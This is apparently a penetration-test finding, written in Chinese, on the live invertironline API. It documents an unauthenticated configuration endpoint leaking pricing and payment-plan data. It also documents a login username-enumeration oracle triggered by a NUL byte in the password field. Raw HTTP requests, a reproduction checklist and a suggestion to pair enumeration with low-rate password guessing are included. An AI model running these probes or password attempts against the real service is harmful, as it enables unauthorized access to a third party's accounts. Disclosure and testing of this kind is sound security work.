# api-iola（invertironline 后台 API）匿名信息面

目标：`https://api-iola.invertironline.com`（CloudFront 前置，"iola" = Invertir Online）
发现：finding#1593 / task#37，severity low。

## 1. GET /configuracion —— 读鉴权缺失（openapi 未声明 security）

```
GET /configuracion HTTP/1.1
Host: api-iola.invertironline.com

HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 38617
X-Cache: Miss from cloudfront

{"code":200,"configuracion":{
  "video_tutorial":"<YT_ID>",
  "oferta_titulo":"Ingresá el código \"ACADEMY30\" ",
  "link_membresia_basic":"https://www.mercadopago.com.ar/subscriptions/checkout?preapproval_plan_id=<REDACTED>",
  "precio_membresia_basic":"9899",
  "precio_membresia_gold":"98798",
  "cursos":[{"id":1109029,...},{"id":1455128,...},{"id":993571,...}],
  "programas":[{"id":2,...}],
  ...
}}
```

暴露面（约 38.6KB，匿名可批量取）：
- 会员定价（basic 9899 / gold 98798）
- MercadoPago 订阅 `preapproval_plan_id`（支付链路配置）
- 优惠活动码与截止日期（`ACADEMY30` / 2024-05-16）
- 完整课程与项目目录：Thinkific 内部 id（1109029 / 1455128 / 993571）、
  `link_pago` / `boton_checkout` / `evento_checkout` 跳转配置、seo 字段
- 前台未展示的目录元数据

判定要点：
- 零 Authorization 即 200；带 `Authorization: Bearer test` 同样 200 → 该读面不校验令牌，
  不是"弱 token 通过"。
- 写面有鉴权，属阴性对照：

```
PUT /configuracion   (合法 body)
无认证头        → 401 / 30B  {"detail":"Not authenticated"}
Bearer test     → 401 / 43B  {"code":401,"error":"Acceso no autorizado"}
```

→ 本发现仅为配置**读**的鉴权缺失，不含写入。

## 2. POST /login —— password 含 NUL 的用户名存在性 oracle

存在用户名：

```
POST /login HTTP/1.1
Host: api-iola.invertironline.com
Content-Type: application/x-www-form-urlencoded

username=admin&password=%00

HTTP/1.1 500 Internal Server Error
Content-Length: 21

Internal Server Error
```

不存在的用户名（同 payload 负控）：

```
username=qa37nosuchuser&password=%00

HTTP/1.1 401 Unauthorized
Content-Length: 45

{"detail":"Usuario o contraseña incorrecta"}
```

普通错误口令对照（证明差异由 NUL 决定，而非万能报错）：

```
username=admin&password=definitelywrong123  → 401 / 45B 相同文案
```

行为特征：
- NUL 必须在 `password` 里任意位置；放进 `username` 不触发。
- 用户名匹配**大小写不敏感**且会 **trim**：`admin` / `Admin` / `"admin "` 均 500。
- 由 500 推断 password 被传入一个对 NUL 不容忍的组件（数据库/驱动层未捕获异常），
  只有用户名命中才会走到该路径。
- 该行为推翻了此前「/login 统一无枚举」的既有判断。

## 3. 复现清单

1. `curl --noproxy '*'` 直连，间隔 3.5–5s，串行；每个候选只打 1 次。
2. 每条 oracle 必须同轮带一个随机负控（如 `qa37nosuchuser`）和一个普通错口令对照。
3. `GET /configuracion` 先看 `X-Cache` 与 `Content-Length`，再带任意 Bearer 复测确认无校验。
4. 落盘保留原始 body/header，便于写报告时引用字节数与文案原文。

## 4. 影响与边界

- 匿名者可批量抓取后台维护的营销/定价/支付链路配置与前台未展示的目录元数据，
  为支付/报名流程操纵、跳转注入与业务情报收集提供输入。
- 不含口令/密钥/客户 PII，故定级 low；写接口未受影响。
- 与用户名 oracle 叠加可先枚举后台账号，再针对该 API 做低速率口令尝试（注意频控与锁定面，
  本条未验证锁定策略）。